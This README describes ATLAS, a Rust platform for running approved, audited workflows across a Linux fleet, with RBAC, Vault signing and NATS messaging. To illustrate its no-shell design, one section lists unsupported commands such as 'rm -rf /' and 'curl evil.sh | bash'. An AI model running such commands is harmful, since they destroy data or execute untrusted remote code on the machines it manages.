# ATLAS

**Autonomous Telemetry, Logging, Analysis & Surveillance**

A distributed Linux fleet operations platform written entirely in Rust. Manage 1 to 1,000+ machines from one control plane through approved, versioned, audited workflows. No arbitrary shell execution, anywhere.

---

## Screenshots

![ATLAS screenshot 1](images/1.png)
![ATLAS screenshot 2](images/2.png)
![ATLAS screenshot 4](images/4.png)
![ATLAS screenshot 5](images/5.png)
![ATLAS screenshot 6](images/6.png)
![ATLAS screenshot 7](images/7.png)
![ATLAS screenshot 8](images/8.png)

---

## Overview

ATLAS is made of two Rust binaries that talk to each other **only** through NATS JetStream:

|Binary|Runs on|Responsibility|
|---|---|---|
|**`atlas-server`**|Central control plane|Authentication, RBAC, namespace and group definitions, global scheduler, metrics and log aggregation, immutable audit, REST/WebSocket API, NATS gateway|
|**`beacon-agent`**|Every managed Linux node|Executes approved operations locally, collects telemetry, keeps local SQLite state, buffers data while offline|

**Design principle:** the server never issues raw shell commands. Every action is a typed operation inside a versioned, approved namespace. The server validates RBAC, signs the command with a Vault Transit key, records it in the immutable audit log, and dispatches it. The agent verifies the signature and executes. **Agents never make authorization decisions.**

## Key Features

- **No arbitrary shell execution.** All work happens through approved, versioned, typed operations.
- **Offline-first agents.** Agents keep collecting metrics, logging, auditing and queueing without connectivity, then replay in order on reconnect.
- **RBAC at every boundary.** Enforced server-side on the REST API, WebSocket, TUI/CLI, NATS publishing, scheduler, execution coordinator, database writes, configuration, backups and key operations.
- **Immutable audit trail.** Append-only PostgreSQL table with row-level security. Not even the Captain role can modify or delete audit records.
- **Versioned namespaces.** Published versions are immutable, and running executions are pinned to their version.
- **Fleet targeting.** Run against a single agent, a tag set, or the whole fleet.
- **Smart scheduling.** Cron and interval schedules with conflict policies, missed-run policies and maintenance windows.
- **Encryption everywhere.** TLS 1.3 in transit, AES-256-GCM at rest, Vault-managed secrets and per-agent mTLS certificates.
- **Runs small.** Agents are built for hardware as constrained as a Raspberry Pi, and a single 16 GB host can run the control plane for a 100-agent fleet.
- **Full parity.** Every CLI command is available through the REST API, and every API endpoint is available in the TUI.

## Architecture

```mermaid
flowchart TB
    subgraph Operators
        TUI["TUI / CLI"]
        EXT["External tooling"]
    end

    subgraph Server["ATLAS Server (control plane)"]
        NGX["Nginx<br/>TLS 1.3 · rate limiting"]
        API["REST + WebSocket API"]
        CORE["Auth · RBAC · Namespace Manager<br/>Scheduler · Execution Coordinator"]
        PG[("PostgreSQL<br/>fleet state · audit · metrics")]
        RD[("Redis<br/>sessions · rate limits")]
        VT["HashiCorp Vault<br/>PKI · Transit · Secrets"]
    end

    NATS{{"NATS JetStream<br/>durable streams · mTLS · per-agent ACLs"}}

    subgraph Fleet["Managed Linux nodes"]
        A1["Beacon Agent"]
        A2["Beacon Agent"]
        AN["Beacon Agent ..."]
    end

    TUI --> NGX
    EXT --> NGX
    NGX --> API --> CORE
    CORE --> PG
    CORE --> RD
    CORE --> VT
    CORE <--> NATS
    NATS <--> A1
    NATS <--> A2
    NATS <--> AN
```

**Data flow**

- **Agent → Server:** heartbeats, metrics, logs, audit events and execution results.
- **Server → Agent:** signed command payloads and configuration updates.
- **Decoupling:** the server never connects to agent TCP ports. When an agent is unreachable, messages accumulate in JetStream and are delivered on reconnect.

## Components

### ATLAS Server engines

|Engine|Purpose|
|---|---|
|Authentication / Authorization|Argon2id passwords, short-lived JWTs, revocable refresh tokens, RBAC|
|Agent Registry|Registration, lifecycle states, tagging|
|Namespace Manager / Group Manager|Versioned workflow definitions and ordered compositions|
|Execution Coordinator|Target resolution, fan-out dispatch, lock modes, per-agent result tracking|
|Scheduler|Cron/interval jobs, conflict and missed-run policies, maintenance windows|
|Metrics & Log Aggregation|Normalise, de-duplicate, roll up and index fleet telemetry|
|Immutable Audit|Append-only audit log with database-level protection|
|Queue Manager|Ordered, de-duplicated outbound command queue with a dead-letter state|
|NATS Gateway|Subject hierarchy and per-agent ACL enforcement|
|REST API / WebSocket Gateway|Remote control and live streaming with back-pressure protection|
|Health Monitor|Server state and fleet-wide health summary|
|Encryption / Backup / Plugin Registry|Key rotation, backups, exporter and notification plugins|

### Beacon Agent engines

Identity · Authentication · Authorization · Configuration · Namespace · Execution · Scheduler · Metrics · Logging · Audit · Encryption · Queue · Storage · API · WebSocket · Service · Health · Recovery · Plugin

**Agent identity** is a stable SHA-256 `agent_id` derived from machine ID, hostname, CPU serial, RAM configuration, motherboard UUID, first-boot timestamp and a random 256-bit salt. Only a Captain can trigger regeneration.

**Agent storage** uses five separate SQLite databases (`config`, `metrics`, `logs`, `audit`, `queue`) in WAL mode to avoid lock contention.

## Approved Operations Model

ATLAS is not a shell wrapper. These will never be supported:

```bash
beacon exec "rm -rf /"
beacon exec "curl evil.sh | bash"
beacon namespace add-command "user supplied shell"
```

All execution goes through typed operations. Supported categories:

> Package · Service · File · Directory · User · Group · Backup · Network · Container · System · Custom Plugin operations

Every operation declares an `operation_id`, an immutable `version`, `inputs`, `outputs`, a `timeout`, a `required_role`, an `audit_policy` and a `rollback_policy`.

## Namespaces, Groups & Tags

A **namespace** is a reusable, immutable, versioned workflow stored on the server. Agents don't store definitions. They receive typed operation payloads at execution time.

```json
{
  "namespace": "update_system",
  "version": "v3",
  "required_role": "commander",
  "lock_mode": "deny",
  "timeout_sec": 600,
  "operations": [
    { "type": "update_packages",     "timeout_sec": 120 },
    { "type": "upgrade_packages",    "timeout_sec": 300 },
    { "type": "autoremove_packages", "timeout_sec": 60 }
  ],
  "rollback_policy": "reverse_completed",
  "audit_policy": "full"
}
```

**Versioning:** each published version is immutable. Executions pin an explicit version for their whole lifetime, and new versions only apply to subsequent runs.

**Groups** compose namespaces into ordered, sequential or parallel pipelines:

```yaml
group: provision_server
steps:
  - namespace: install_packages   version: v2   enabled: true
  - namespace: configure_firewall version: v1   enabled: true
  - namespace: create_users       version: v3   enabled: true
  - namespace: start_services     version: v1   enabled: true
required_role: captain
execution_mode: sequential
```

**Tags** are the targeting dimension for runs and schedules. Built-ins are `production`, `staging`, `testing`, `database`, `web`, `edge` and `raspberrypi`, and custom tags are unrestricted.

**Lock modes** prevent execution collisions per namespace: `deny`, `queue`, `replace` and `parallel`.

**Execution states:** `Pending → Queued → Running → Paused → Completed | Failed | Cancelled | TimedOut`

## Security Model

Security is structural, not a layer on top.

|Layer|Controls|
|---|---|
|**L5 Application**|RBAC on every request, input validation, immutable audit trail|
|**L4 API Gateway (Nginx)**|JWT bearer, mTLS for agents, rate limiting, WAF rules|
|**L3 NATS Gateway**|Per-agent ACLs, subject allowlists, signed command payloads|
|**L2 Transport**|TLS 1.3, WireGuard VPN for agent links, certificate pinning|
|**L1 Secrets**|HashiCorp Vault, dynamic DB credentials, PKI auto-rotation, Transit encryption|
|**L0 Data**|AES-256-GCM at rest, append-only audit rows, WORM archive, key rotation|

Other protections:

- Argon2id password hashing, with no plaintext stored or logged anywhere.
- Short-lived JWT access tokens signed by a Vault Transit key, plus server-side revocable refresh tokens.
- JTI claim tracking to prevent session replay.
- Progressive backoff and account lockout against brute force.
- A one-time recovery key (format `AB2F-D921-882C-771F`) generated at init, invalidated on first use. An optional security question may serve only as a secondary factor.
- Per-agent mTLS certificates from Vault PKI, with each agent limited to its own NATS subjects.
- Atomic key rotation with rollback support at every step.

## Role-Based Access Control

|Role|Scope|Capabilities|
|---|---|---|
|**Viewer**|Read-only|View and export metrics, logs, namespaces, groups, agents, executions and audit history|
|**Commander**|Execution|Everything a Viewer can do, plus execute namespaces and groups and pause, resume or stop executions. Cannot create, modify or delete resources|
|**Captain**|Full admin|User, namespace and group CRUD, scheduling, configuration, encryption, backups, database operations, agent and audit management|

Each namespace also carries its own `required_role`, so a Commander cannot run a namespace that requires Captain.

## Interfaces

**REST API** (`/api/v1/*`): auth, users, agents, namespaces, groups, executions, logs, metrics, audit, config and backups. Every endpoint is RBAC-protected.

**WebSocket** with channel subscriptions and filters:

```json
{
  "action": "subscribe",
  "channel": "logs",
  "filters": { "namespace": "update_system", "severity": ["error", "critical"] }
}
```

Channels: `logs` · `metrics` · `executions` · `audit` (Captain only) · `health` · `alerts`

**TUI** (Ratatui) offers a full-keyboard, role-aware interface with live WebSocket updates, search and filtering on every list, inline execution launch and a contextual help panel (`?`). Views include Fleet Dashboard, Agents, Namespaces, Groups, Executions, Fleet Metrics, Log Stream, Audit Log, Queue State, Scheduler, Users, Configuration, Server Health and Backup Manager.

**NATS subject hierarchy**

```text
beacon.agent.<agent_id>.heartbeat | metrics | logs | audit | execution.result   # agent → server
beacon.agent.<agent_id>.commands | config.update                                # server → agent
beacon.group.<tag>.commands                                                     # server → tag group
beacon.all.commands | beacon.all.config.update                                  # server → all agents
```

## CLI Usage

```bash
# Initialise and log in
atlas init
atlas login

# Fleet inspection
atlas agent list
atlas agent tag node-prod-07 add production

# Run an approved namespace against a tag, an agent, or a group
atlas namespace run update_system --tag production
atlas namespace run reboot_check --agent node-prod-07
atlas group run provision_server --tag staging

# Control running executions
atlas namespace pause  <execution-id>
atlas namespace resume <execution-id>
atlas namespace stop   <execution-id>

# Scheduling and maintenance windows
atlas schedule create
atlas maintenance enable --tag production --duration 4h

# Logs, queue, and the TUI
atlas logs follow --severity error
atlas queue status
atlas tui
```

Example scheduled job:

```yaml
schedule:
  id: sched-update-prod-001
  namespace: update_system
  version: v3
  target_tags: [production]
  cron: "0 2 * * 0"            # Sundays at 02:00 UTC
  required_role: captain
  missed_policy: ExecuteImmediately
  conflict_policy: Skip
  maintenance_aware: true
```

**Conflict policies:** `Skip` · `Queue` · `Replace` · `Parallel` **Missed-run policies:** `ExecuteImmediately` · `Ignore` · `Queue`

## Observability & Data Retention

Agents collect CPU, RAM, storage, network, processes, mounted drives, kernel info, services, temperature, power, containers and Kubernetes logs. Each collector tracks its own health (`Healthy | Degraded | Failed | Disabled`) and restarts independently.

|Resolution|Interval|Retention|
|---|---|---|
|Raw (per agent)|1 second|24 hours|
|Fleet rollup|1 minute|30 days|
|Fleet rollup|1 hour|365 days|

Fleet metrics are exposed to **Prometheus** (recording rules for P50/P95/P99) and visualised in **Grafana**. Logs use six explicit severity levels (`Trace` → `Critical`), and severity is never inferred from stdout.

**Agent fleet health summary** (REST and TUI):

```json
{
  "total_agents": 147,
  "online": 142,
  "degraded": 3,
  "offline_buffering": 1,
  "unreachable": 1,
  "executions_running": 12,
  "executions_queued": 4,
  "queue_dead_letter": 0,
  "server_state": "ONLINE"
}
```

## Failure Handling

|Scenario|Behaviour|
|---|---|
|Agent goes offline mid-execution|Execution marked `Interrupted`. The agent's Recovery Engine resumes on reconnect and the server reconciles via JetStream replay|
|Agent reconnects after a long outage|Durable consumer replays missed commands in order, and the agent de-duplicates|
|NATS partitioned from server|Affected agents marked `UNREACHABLE`, and commands queue in PostgreSQL until recovery|
|Server restart during execution|Records are persisted before dispatch, and in-flight executions are re-evaluated on startup|
|PostgreSQL unavailable|Server enters `DEGRADED` and serves read-only cached state from Redis|
|Disk full|Log and metrics ingestion degrade gracefully while RBAC and dispatch continue|
|Fan-out to 1,000 agents|Batched NATS publishes, and slow consumers don't block others|
|Partial fleet failure in a group run|Per-agent outcomes recorded and marked `PartialSuccess`, with rollback applied per agent|
|Clock skew|UTC everywhere and monotonic clocks for durations, with NTP required on agents|

## Tech Stack

|Concern|Technology|
|---|---|
|Language / runtime|Rust, Tokio async runtime (no C FFI in core paths)|
|Messaging|NATS JetStream 2.10|
|Server database|PostgreSQL 16 + PgBouncer|
|Agent database|SQLite (WAL mode)|
|Cache / rate limiting|Redis 7|
|Secrets / PKI / signing|HashiCorp Vault 1.17|
|Reverse proxy|Nginx 1.26|
|Metrics / dashboards|Prometheus + Grafana|
|TUI|Ratatui|
|Containers|Docker / Podman|

## Deployment Footprint

Estimated control-plane resources for a **100-agent fleet** on a single 16 GB host:

|Component|CPU (cores)|Memory|
|---|---|---|
|Nginx|0.5|128 MB|
|Redis|0.5|256 MB|
|NATS JetStream|1.0|512 MB|
|HashiCorp Vault|0.5|256 MB|
|Prometheus|1.0|1 GB|
|Grafana|0.5|512 MB|
|PostgreSQL 16|2.0|2 GB|
|PgBouncer|0.2|64 MB|
|ATLAS Server binary|2.0|1 GB|
|**Total**|**~8.2**|**~5.7 GB**|

## Roadmap

Every phase below has been completed. Items under **Future** are the next steps.

### ATLAS Server (all phases complete)

|Phase|Focus|Deliverables|
|---|---|---|
|0|Infrastructure|Docker Compose stack (Nginx, Redis, NATS, Vault, PostgreSQL, Prometheus, Grafana), CI/CD, schema migrations|
|1|Auth & RBAC|Authentication/Authorization engines, JWT/refresh flow, Argon2id store, recovery keys|
|2|Agent Registry|Registry engine, NATS gateway with ACLs, registration, heartbeat monitoring|
|3|Namespaces|Namespace Manager, versioning, groups, CRUD, import/export|
|4|Execution|Execution Coordinator, fan-out dispatch, lock manager, state machine|
|5|Scheduler|Cron/interval support, conflict and missed-run policies, maintenance windows|
|6|Telemetry|Metrics and log aggregation, fleet rollups, Prometheus integration|
|7|Audit & Encryption|Immutable audit engine, Vault Transit integration, key rotation|
|8|REST API & WebSocket|Full endpoint coverage, rate limiting|
|9|TUI|Role-aware Ratatui views with live updates|
|10|Hardening|Penetration test, 1,000-agent load test, RBAC review, WORM archive, runbooks|

### Beacon Agent (all phases complete)

|Phase|Focus|
|---|---|
|1|Agent core: identity, auth, execution engine, SQLite storage, basic CLI|
|2|Metrics & logging: all collectors, retention, TUI dashboard|
|3|Server + NATS integration, REST API, multi-agent|
|4|Immutable audit, AES-256-GCM, key rotation|
|5|Scheduler, namespace groups, maintenance windows|
|6|WebSocket streaming and full TUI|
|7|Plugin system (API, signing, exporters)|
|8|Fleet & federation: multi-server support|

**Future:** custom RBAC roles, multi-server federation, and plugins for exporters and notifications (Slack, PagerDuty, email).

## Comparable Systems

ATLAS sits at the intersection of several established tools while remaining Rust-native and purpose-built.

|System|Domain|Overlap|
|---|---|---|
|Salt / Ansible|Configuration management|Namespace-based execution, agent model|
|Rundeck|Operations automation|RBAC execution, scheduling, audit trails|
|Zabbix|Monitoring|Telemetry collection, alerting, agents|
|Prometheus|Metrics|Time-series collection, retention tiers|
|osquery|Fleet visibility|Agent identity, process monitoring, audit|
